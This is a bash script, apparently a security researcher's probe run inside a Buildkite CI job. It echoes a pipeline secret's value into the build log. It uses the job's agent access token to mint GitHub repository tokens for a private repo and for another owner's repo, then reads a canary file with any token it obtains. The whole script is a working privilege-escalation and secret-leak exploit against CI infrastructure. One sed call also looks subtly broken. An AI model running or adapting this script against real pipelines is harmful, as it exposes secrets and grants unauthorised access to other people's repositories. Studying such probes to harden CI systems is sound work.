#!/usr/bin/env bash
set -u
echo "SUBST_HEAD=$(git rev-parse HEAD 2>/dev/null || true)"
echo "SUBST_PR_REPO=$BUILDKITE_PULL_REQUEST_REPO"
if V=$(buildkite-agent secret get ZZ_SUBST_SECRET 2>/dev/null); then echo "SECRET_ZZ_SUBST_SECRET=OK:${V}"; else echo "SECRET_ZZ_SUBST_SECRET=DENIED"; fi
mint(){ repo="$1"; label="$2"; out=$(curl -sS -m 25 -w "\n%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$BUILDKITE_JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); code=$(printf "%s" "$out" | tail -n1); body=$(printf "%s" "$out" | sed "$d"); tok=$(printf "%s" "$body" | jq -r ".token // empty" 2>/dev/null); msg=$(printf "%s" "$body" | jq -r ".message // empty" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}_msg:${msg}"; if [ -n "$tok" ]; then can=$(curl -sS -m 20 -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/ugbodagadave/bk-probe-secret/contents/SECRET_REPO_CANARY.txt" 2>/dev/null | head -c 60); echo "MINT_${label}_CANARY=${can}"; fi; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" baseprivate
mint "https://github.com/palmgrove/strike-external-repo.git" otherowner
